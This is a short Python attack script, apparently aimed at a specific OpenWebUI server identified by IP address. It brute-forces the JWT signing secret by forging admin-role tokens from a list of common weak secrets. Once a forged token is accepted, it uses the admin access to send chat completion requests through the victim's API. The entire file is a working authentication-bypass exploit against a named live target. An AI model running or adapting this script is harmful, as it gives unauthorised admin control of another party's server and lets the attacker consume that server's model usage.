"""暴力试 JWT 密钥 — OpenWebUI"""
import requests,json,urllib3,jwt,time
urllib3.disable_warnings()
BASE="http://107.172.252.204:3000"
s=requests.Session();s.verify=False

secrets=["t0p-s3cr3t","secret","your-secret-key","changeme","admin","123456","password",
         "jwt-secret","openwebui","supersecret","mysecret","secret-key","jwt_key","open-webui",
         "default","jwt_secret","webui-secret","open_webui","litellm","sk-secret"]

for sec in secrets:
    try:
        tok=jwt.encode({"id":"admin","name":"admin","role":"admin","iat":int(time.time())},sec,algorithm="HS256")
    except:continue
    auth={"Authorization":f"Bearer {tok}","Content-Type":"application/json"}
    r=s.post(f"{BASE}/api/v1/chats/new",json={"chat":{"title":"test"}},headers=auth,timeout=8)
    if r.status_code!=401 and r.status_code!=403:
        print(f"✅ HS256 secret='{sec}' → {r.status_code}: {r.text[:100]}")
        # 试发消息
        r2=s.post(f"{BASE}/api/v1/chat/completions",json={
            "model":"gpt-3.5-turbo",
            "messages":[{"role":"user","content":"1+1=?"}]
        },headers=auth,timeout=25)
        if r2.status_code==200:
            j=r2.json()
            msg=j.get("choices",[{}])[0].get("message",{}).get("content","")
            print(f"   AI: {msg}")
        else:
            print(f"   chat: {r2.status_code}: {r2.text[:200]}")
        break
    # else: print(f"✗ {sec}: {r.status_code}")

print("Done.")
